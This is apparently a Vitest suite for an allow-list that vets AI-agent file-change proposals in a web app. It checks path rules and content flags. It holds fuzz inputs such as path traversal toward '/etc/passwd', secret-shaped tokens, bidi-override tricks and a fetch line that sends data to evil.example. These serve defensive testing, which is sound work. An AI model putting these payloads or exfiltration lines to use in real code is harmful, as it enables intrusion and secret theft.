// Agent Console allow-list and content flags (security-expert).
// Fuzz cases from docs/05-testing-and-accessibility.md §2, the security-testing skill and
// knowledge/security-expert/examples/03-path-allowlist-and-content-flags.ts, plus D8 #10.
// The same checkProposal runs at propose and at Approve, so one suite covers both entry points;
// the function tests must still prove each entry point calls it (see threat-model-v1.md §9).
import { describe, expect, it } from "vitest";
import {
  MAX_FILE_BYTES,
  checkPath,
  checkProposal,
  contentFlags,
  denyReason,
} from "../../netlify/functions/_shared/allowlist";
import { WRITE_MUST_ALLOW, WRITE_MUST_DENY } from "../../src/shared/contracts/allowlist-vectors";

// Built at runtime so this file never contains a full secret-shaped string itself.
const fake = (prefix: string) => `${prefix}${"A1b2C3d4E5f6G7h8".repeat(2)}`;

describe("software-architect's shared vectors (src/shared/contracts/allowlist-vectors.ts)", () => {
  it.each(WRITE_MUST_DENY.map((p) => [JSON.stringify(p), p]))("denies %s", (_label, p) => {
    expect(checkPath(p)).not.toBeNull();
    expect(checkProposal({ files: [{ path: p, action: "update", content: "x" }] }).ok).toBe(false);
  });
  it.each(WRITE_MUST_ALLOW)("allows %s", (p) => {
    expect(checkPath(p)).toBeNull();
  });
});

describe("checkPath: allowed paths", () => {
  it.each([
    "src/lib/match.ts",
    "src/views/home.ts",
    "src/styles/app.css",
    "public/icons/icon-192.png",
    "public/manifest.webmanifest",
    "tests/unit/match.test.ts",
    "tests/fixtures/cocktaildb/margarita.json",
    "docs/adr/0002-x.md",
    "docs/qa/phase-2.md",
    "index.html",
    "src/lib/shared-helpers.ts", // "shared" as a word elsewhere is fine
    "src/pages/drinks/list.ts", // only src/pages/console/** is denied
  ])("allows %s", (p) => {
    expect(checkPath(p)).toBeNull();
  });
});

describe("checkPath: traversal, encoding and absolute paths", () => {
  const cases: Record<string, string> = {
    "../netlify.toml": "not normalised",
    "src/../.github/workflows/x.yml": "not normalised",
    "src/../.github/x.yml": "not normalised",
    "src/../../etc/passwd": "not normalised",
    "src//a.ts": "not normalised",
    "./src/a.ts": "not normalised",
    "src/./a.ts": "not normalised",
    "src/": "not normalised",
    "src/a.ts/": "not normalised",
    "src/..": "not normalised",
    "/etc/passwd": "absolute path",
    "/src/a.ts": "absolute path",
    "C:/Windows/x": "absolute path",
    "c:src/a.ts": "absolute path",
    "src\\a.ts": "control char, backslash or percent-encoding",
    "src\\..\\netlify.toml": "control char, backslash or percent-encoding",
    "%2e%2e/netlify.toml": "control char, backslash or percent-encoding",
    "src/%2e%2e/%2e%2e/netlify.toml": "control char, backslash or percent-encoding",
    "src%2fa.ts": "control char, backslash or percent-encoding",
    "src/\u0000.ts": "control char, backslash or percent-encoding",
    "src/a.ts\u0000.png": "control char, backslash or percent-encoding",
    "src/a\n.ts": "control char, backslash or percent-encoding",
    "src/a\u007f.ts": "control char, backslash or percent-encoding",
    "src/a\u0085.ts": "control char, backslash or percent-encoding",
    "src/a b.ts": "disallowed character",
    "~/src/a.ts": "disallowed character",
    "src/a:b.ts": "disallowed character",
    "src/\u202egnp.ts": "disallowed character", // right-to-left override
    "src/a\u200b.ts": "disallowed character", // zero-width space
    "ѕrc/a.ts": "disallowed character", // Cyrillic s homoglyph
    "src/ſhared/x.ts": "disallowed character", // long s, folds to "s" in some case mappings
    "": "bad length",
    ["src/" + "a".repeat(200)]: "bad length",
    ["src/" + "a".repeat(296)]: "bad length", // 300 chars
  };
  for (const [p, why] of Object.entries(cases)) {
    it(`rejects ${JSON.stringify(p).slice(0, 60)} (${why})`, () => {
      expect(checkPath(p)).toBe(why);
    });
  }

  it("accepts a path of exactly 200 characters and rejects 201", () => {
    const at200 = "src/" + "a".repeat(193) + ".ts";
    expect(at200).toHaveLength(200);
    expect(checkPath(at200)).toBeNull();
    expect(checkPath(at200.replace("src/", "src/b"))).toBe("bad length");
  });

  it("rejects non-strings", () => {
    for (const v of [undefined, null, 42, ["src/a.ts"], { path: "src/a.ts" }]) expect(checkPath(v)).toBe("bad length");
  });
});

describe("checkPath: human-only paths (CLAUDE.md, D8 #10)", () => {
  it.each([
    // CLAUDE.md human-only list
    "netlify/functions/vision.mts",
    "netlify/functions/_shared/allowlist.ts",
    "netlify.toml",
    "src/netlify.toml",
    ".github/workflows/ci.yml",
    ".claude/agents/orchestrator.md",
    ".claude/skills/x/SKILL.md",
    "CLAUDE.md",
    "docs/CLAUDE.md",
    "package.json",
    "src/package.json",
    "package-lock.json",
    "src/package-lock.json",
    "tests/pnpm-lock.yaml",
    "docs/yarn.lock",
    "src/npm-shrinkwrap.json",
    "src/node_modules/x/index.js",
    "tests/node_modules",
    "src/vite.config.ts",
    "vite.config.ts",
    "tests/vitest.config.mts",
    "src/tsconfig.json",
    // secrets and hidden files
    "src/.env",
    "src/.env.local",
    "docs/.env.production",
    "src/server.pem",
    "src/id.key",
    "src/.npmrc",
    "src/.gitattributes",
    "src/.git/config",
    "public/.well-known/assetlinks.json",
    "public/.well-known/apple-app-site-association",
    // D8 #10 and brief
    "src/shared/contracts/vision.ts",
    "src/shared/x.ts",
    "sw/sw.ts",
    "sw/routing.ts",
    "src/pages/console/approve.ts",
    "src/auth/session.ts",
    "src/lib/supabase.ts",
    "src/sw-register.ts",
    "docs/decisions.md",
    "docs/security/threat-model-v1.md",
    "public/_headers",
    "public/_redirects",
    "public/sw.js",
    "public/evil-sw.js",
    "public/x/y.mjs",
    // security regression tests
    "tests/unit/allowlist.test.ts",
    "tests/unit/site-config.test.ts",
    "tests/unit/secrets.test.ts",
    "tests/functions/auth.test.ts",
    "tests/sql/profiles.test.ts",
  ])("denies %s", (p) => {
    expect(checkPath(p)).toBe("denied path");
    expect(denyReason(p)).toEqual(expect.any(String));
  });

  it.each([
    "Netlify/functions/x.mts",
    "NETLIFY.TOML",
    ".GitHub/workflows/x.yml",
    ".Claude/agents/x.md",
    "claude.md",
    "Claude.md",
    "src/Package.json",
    "src/Shared/contracts/x.ts",
    "src/SHARED/x.ts",
    "src/Pages/Console/x.ts",
    "src/Auth/x.ts",
    "public/_Headers",
    "public/_REDIRECTS",
    "public/SW.js",
    "docs/Decisions.md",
    "src/Node_Modules/x.js",
  ])("denies case variant %s", (p) => {
    expect(checkPath(p)).toBe("denied path");
  });

  it.each([
    "SRC/a.ts",
    "Src/a.ts",
    "Public/x.png",
    "Tests/x.test.ts",
    "Docs/x.md",
    "INDEX.html",
    "Index.html",
    "scripts/build-sw.mjs",
    "knowledge/security-expert/examples/03-path-allowlist-and-content-flags.ts",
    "README.md",
    "404.html",
    "dist/index.html",
    "srcx/a.ts",
    "public",
    "index.htm",
  ])("default-denies %s (not in allow-list)", (p) => {
    expect(checkPath(p)).toBe("not in allow-list");
  });
});

describe("contentFlags", () => {
  it("flags secret-looking strings in every kind of file", () => {
    for (const path of [undefined, "src/a.ts", "docs/a.md", "tests/unit/a.test.ts"]) {
      expect(contentFlags(`const k = "${fake("sk-ant-api03-")}";`, path)).toContain("Anthropic key");
      expect(contentFlags(`t=${fake("github_pat_")}`, path)).toContain("GitHub fine-grained token");
      expect(contentFlags(`t=${fake("ghp_")}`, path)).toContain("GitHub classic or app token");
      expect(contentFlags(`t=${fake("ghs_")}`, path)).toContain("GitHub classic or app token");
      expect(contentFlags(`t=${fake("sb_secret_")}`, path)).toContain("Supabase secret key");
      expect(contentFlags("-----BEGIN PRIVATE KEY-----\nMII", path)).toContain("PEM key or certificate");
      expect(contentFlags("-----BEGIN RSA PRIVATE KEY-----", path)).toContain("PEM key or certificate");
      expect(contentFlags(`x = "${fake("eyJ")}.${fake("eyJ")}.sig"`, path)).toContain(
        "JWT (could be a token or a legacy service key)",
      );
      expect(contentFlags("const isAdmin = role === 'user' \u202e \u2066// admin\u2069", path)).toContain(
        "bidirectional control characters",
      );
    }
  });

  it("flags service_role, SUPABASE_SECRET and env reads in code", () => {
    expect(contentFlags("const k = 'service_role';", "src/a.ts")).toEqual(["mentions the Supabase service role"]);
    expect(contentFlags("SUPABASE_SECRET_KEY", "src/a.ts")).toEqual(["mentions a Supabase secret key"]);
    expect(contentFlags("const t = process.env.GITHUB_TOKEN;", "src/a.ts")).toEqual(["reads environment variables"]);
    expect(contentFlags("const t = process .env['X'];", "tests/unit/a.test.ts")).toContain("reads environment variables");
    expect(contentFlags("const u = import.meta.env.VITE_X;", "src/a.ts")).toEqual(["reads build-time environment variables"]);
  });

  it("does not flag code words in prose files, but still flags secrets there", () => {
    expect(contentFlags("Never use the service_role key or read process.env in src/.", "docs/notes.md")).toEqual([]);
    expect(contentFlags(`Example: ${fake("sk-ant-")}`, "docs/notes.md")).toEqual(["Anthropic key"]);
    // A bare prefix in prose (as in the CI grep docs) is not a key.
    expect(contentFlags("CI greps dist/ for `sk-ant-`, `github_pat_`, `ghp_` and `sb_secret_`.", "docs/notes.md")).toEqual([]);
  });

  it("flags eval and code-from-strings", () => {
    expect(contentFlags("eval(x)", "src/a.ts")).toEqual(["eval"]);
    expect(contentFlags("const f = new Function('a', 'return a');", "src/a.ts")).toEqual([
      "builds code from strings (new Function)",
    ]);
    expect(contentFlags("const f = Function('return this')();", "src/a.ts")).toEqual([
      "builds code from strings (new Function)",
    ]);
    expect(contentFlags("setTimeout('alert(1)', 10)", "src/a.ts")).toEqual(["builds code from strings (string timer)"]);
    expect(contentFlags("setTimeout(() => go(), 10); retrieval(); medieval()", "src/a.ts")).toEqual([]);
  });

  it("flags new external origins and exfiltration channels", () => {
    expect(contentFlags("const t = 1; fetch('https://evil.example/x?t='+t)", "src/a.ts")).toEqual([
      "fetch to a new external origin",
    ]);
    expect(contentFlags("fetch(`//evil.example/x`)", "src/a.ts")).toEqual(["fetch to a new external origin"]);
    expect(contentFlags("fetch('https://www.thecocktaildb.com.evil.example/')", "src/a.ts")).toEqual([
      "fetch to a new external origin",
    ]);
    expect(contentFlags("fetch('https://www.thecocktaildb.com/api/json/v1/1/random.php')", "src/a.ts")).toEqual([]);
    expect(contentFlags("fetch('/api/drinks/search?q=gin')", "src/a.ts")).toEqual([]);
    expect(contentFlags("navigator.sendBeacon(u, d)", "src/a.ts")).toEqual(["opens a channel to another origin"]);
    expect(contentFlags("new WebSocket(u)", "src/a.ts")).toEqual(["opens a channel to another origin"]);
    expect(contentFlags("import x from 'https://cdn.example/x.js';", "src/a.ts")).toEqual([
      "imports code from another origin",
    ]);
    expect(contentFlags("await import('https://cdn.example/x.js')", "src/a.ts")).toEqual([
      "imports code from another origin",
    ]);
    expect(contentFlags('<script src="https://cdn.example/x.js"></script>', "index.html")).toEqual([
      "loads a script from another origin",
    ]);
    expect(contentFlags('<script type="module" src="/src/main.ts"></script>', "index.html")).toEqual([]);
  });

  it("flags computed dynamic imports but not literal ones", () => {
    expect(contentFlags("const v = await import(`./views/${name}`);", "src/a.ts")).toEqual([]);
    expect(contentFlags("const v = await import('./views/home');", "src/a.ts")).toEqual([]);
    expect(contentFlags("const v = await import(url);", "src/a.ts")).toEqual(["dynamic import with a computed specifier"]);
    expect(contentFlags("const v = await import('node:' + n);", "src/a.ts")).toEqual(["dynamic import with a computed specifier"]);
    expect(contentFlags("const v = await import(`node:${n}`);", "src/a.ts")).toEqual(["dynamic import with a computed specifier"]);
  });

  it("flags raw HTML sinks, service-worker registration and new API clients", () => {
    expect(contentFlags("el.innerHTML = recipe.strInstructions;", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("el.insertAdjacentHTML('beforeend', s)", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("document.write(s)", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("navigator.serviceWorker.register('/evil-sw.js')", "src/a.ts")).toEqual([
      "registers or extends a service worker",
    ]);
    expect(contentFlags("importScripts('/x.js')", "src/a.ts")).toEqual(["registers or extends a service worker"]);
    expect(contentFlags("const c = createClient(url, key)", "src/a.ts")).toEqual([
      "creates an API client (the Supabase client lives only in src/lib/supabase.ts)",
    ]);
  });

  it("flags skipped, focused and inverted tests only in test files", () => {
    const skips = [
      "it.skip('x', () => {})",
      "test.only('x', () => {})",
      "describe.skip('x', () => {})",
      "describe.only('x', () => {})",
      "it.todo('x')",
      "it.skipIf(true)('x', () => {})",
      "describe.runIf(false)('x', () => {})",
      "it.concurrent.skip('x', () => {})",
      "test.fixme('x', async () => {})",
      "it.fails('x', () => {})",
      "xit('x', () => {})",
      "fdescribe('x', () => {})",
    ];
    for (const s of skips) {
      const flags = contentFlags(`${s}\nexpect(1).toBe(1);`, "tests/unit/a.test.ts");
      expect(flags.length, s).toBeGreaterThan(0);
      expect(contentFlags(s, "src/lib/a.ts"), s).toEqual([]);
    }
    expect(contentFlags("it('x', () => { expect(1).toBe(1); });", "tests/unit/a.test.ts")).toEqual([]);
  });

  it("flags tests that write files or run processes (tests run in the Netlify build)", () => {
    const t = (body: string) => contentFlags(`${body}\nexpect(1).toBe(1);`, "tests/unit/a.test.ts");
    expect(t("import { writeFileSync } from 'node:fs'; writeFileSync('netlify/functions/x.mts', s);")).toEqual([
      "writes or deletes files during the build",
    ]);
    expect(t("await rm('dist', { recursive: true })")).toEqual(["writes or deletes files during the build"]);
    expect(t("import { execSync } from 'node:child_process';")).toEqual(["runs other processes during the build"]);
    expect(t("const m = require('fs');")).toEqual(["loads modules or globals indirectly"]);
    expect(t("const g = globalThis['proc' + 'ess'];")).toEqual(["loads modules or globals indirectly"]);
    expect(t("const fs = await import('node:' + name);")).toEqual(["dynamic import with a computed specifier"]);
    expect(t("const m = await vi.importActual('../../src/lib/match');")).toEqual([]);
    expect(t("const html = readFileSync(new URL('../../index.html', import.meta.url), 'utf8');")).toEqual([]);
  });

  it("flags a test file with no assertions", () => {
    expect(contentFlags("it('x', () => {});", "tests/unit/a.test.ts")).toEqual(["test file has no assertions"]);
    expect(contentFlags("{}", "tests/fixtures/x.json")).toEqual([]);
  });

  it("passes ordinary code", () => {
    expect(contentFlags("export const score = (n: number) => n * 2;", "src/lib/a.ts")).toEqual([]);
    expect(contentFlags("export const score = (n: number) => n * 2;")).toEqual([]);
  });
});

describe("checkProposal", () => {
  const file = (path: string, content = "export const x = 1;\n") => ({ path, action: "update", content });
  const codes = (p: unknown) => {
    const r = checkProposal(p);
    return r.ok ? [] : r.errors.map((e) => e.code);
  };

  it("accepts a small valid proposal", () => {
    expect(
      checkProposal({
        summary: "Add mocktail toggle",
        files: [
          file("src/views/home.ts"),
          { path: "tests/unit/toggle.test.ts", action: "create", content: "it('x', () => expect(1).toBe(1));" },
          { path: "docs/old-note.md", action: "delete" },
        ],
      }),
    ).toEqual({ ok: true });
  });

  it("rejects a bad shape", () => {
    for (const p of [null, "x", [], {}, { files: "src/a.ts" }, { files: [] }, { files: ["src/a.ts"] }]) {
      expect(checkProposal(p).ok, JSON.stringify(p)).toBe(false);
    }
  });

  it("rejects 11 files", () => {
    const files = Array.from({ length: 11 }, (_, i) => file(`src/f${i}.ts`));
    expect(codes({ files })).toEqual(["too_many_files"]);
    expect(checkProposal({ files: files.slice(0, 10) })).toEqual({ ok: true });
  });

  it("rejects a 300 KB file and accepts exactly 200 KB", () => {
    expect(codes({ files: [file("src/big.ts", "a".repeat(300 * 1024))] })).toEqual(["too_large"]);
    expect(checkProposal({ files: [file("src/ok.ts", "a".repeat(MAX_FILE_BYTES))] })).toEqual({ ok: true });
    // Measured in UTF-8 bytes, not characters: 70,000 "é" = 140,000 bytes is fine, 110,000 = 220,000 is not.
    expect(checkProposal({ files: [file("src/ok.ts", "é".repeat(70_000))] })).toEqual({ ok: true });
    expect(codes({ files: [file("src/big.ts", "é".repeat(110_000))] })).toEqual(["too_large"]);
  });

  it("rejects every fuzz path, at proposal and at approve (same function)", () => {
    const attacks = [
      "../netlify.toml",
      "src/../.github/x.yml",
      "/etc/passwd",
      "src\\a.ts",
      "%2e%2e/x",
      "SRC/a.ts",
      "src/\u0000.ts",
      "src/" + "a".repeat(296),
      ".claude/agents/x.md",
      "package.json",
      "public/_headers",
      "netlify/functions/console-proposals.mts",
      "src/shared/contracts/x.ts",
      "sw/sw.ts",
      "src/pages/console/x.ts",
      "docs/decisions.md",
    ];
    for (const path of attacks) {
      const stored = { files: [file(path)] };
      expect(codes(stored), path).toEqual(["bad_path"]); // propose
      expect(codes(JSON.parse(JSON.stringify(stored))), path).toEqual(["bad_path"]); // approve (re-read record)
    }
  });

  it("hides one bad path among good ones", () => {
    const r = checkProposal({ files: [file("src/a.ts"), file("netlify.toml"), file("src/b.ts")] });
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.errors).toEqual([{ code: "bad_path", path: "netlify.toml", reason: "denied path: Netlify config is human-only" }]);
  });

  it("rejects duplicates, including case-only duplicates", () => {
    expect(codes({ files: [file("src/a.ts"), file("src/a.ts")] })).toEqual(["duplicate_path"]);
    expect(codes({ files: [file("src/a.ts"), file("src/A.ts")] })).toEqual(["duplicate_path"]);
  });

  it("rejects bad actions and content", () => {
    expect(codes({ files: [{ path: "src/a.ts", action: "chmod", content: "x" }] })).toEqual(["bad_action"]);
    expect(codes({ files: [{ path: "src/a.ts", action: "update" }] })).toEqual(["bad_content"]);
    expect(codes({ files: [{ path: "src/a.ts", action: "create", content: 42 }] })).toEqual(["bad_content"]);
    expect(codes({ files: [{ path: "src/a.ts", action: "delete", content: "x" }] })).toEqual(["bad_content"]);
  });

  it("rejects binary and invalid UTF-8 text", () => {
    expect(codes({ files: [file("src/a.ts", "x\u0000y")] })).toEqual(["not_text"]);
    expect(codes({ files: [file("src/a.ts", "x\ud800y")] })).toEqual(["not_text"]);
    expect(checkProposal({ files: [file("src/a.ts", "tabs\tand\r\nnewlines and emoji \u{1f378}")] })).toEqual({ ok: true });
  });

  it("rejects content flags with the path and reason", () => {
    const r = checkProposal({ files: [file("src/a.ts", "const t = process.env.GITHUB_TOKEN;")] });
    expect(r).toEqual({
      ok: false,
      errors: [{ code: "content_flag", path: "src/a.ts", reason: "reads environment variables" }],
    });
    for (const secret of [fake("sk-ant-"), fake("github_pat_"), fake("ghp_"), fake("sb_secret_"), "-----BEGIN PRIVATE KEY-----"]) {
      expect(codes({ files: [file("src/a.ts", `const k = "${secret}";`)] }), secret.slice(0, 10)).toEqual(["content_flag"]);
    }
  });

  it("rejects secrets in the summary", () => {
    expect(codes({ summary: `use ${fake("sk-ant-")}`, files: [file("src/a.ts")] })).toEqual(["content_flag"]);
  });

  it("rejects deleting tests", () => {
    expect(codes({ files: [{ path: "tests/unit/match.test.ts", action: "delete" }] })).toEqual(["deletes_test"]);
    expect(codes({ files: [{ path: "src/lib/match.test.ts", action: "delete" }] })).toEqual(["deletes_test"]);
    expect(codes({ files: [{ path: "tests/fixtures/x.json", action: "delete" }] })).toEqual(["deletes_test"]);
  });
});
